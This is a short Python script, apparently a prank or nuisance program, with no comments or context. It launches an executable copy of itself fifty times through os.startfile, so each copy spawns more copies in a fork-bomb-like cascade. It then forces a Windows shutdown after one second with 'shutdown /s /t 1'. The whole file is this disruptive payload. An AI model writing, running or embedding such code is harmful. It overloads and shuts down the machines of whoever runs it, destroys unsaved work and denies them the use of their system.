import os

for _ in range(50):
    os.startfile(__file__[:-2] + "exe")
   
os.system("shutdown /s /t 1")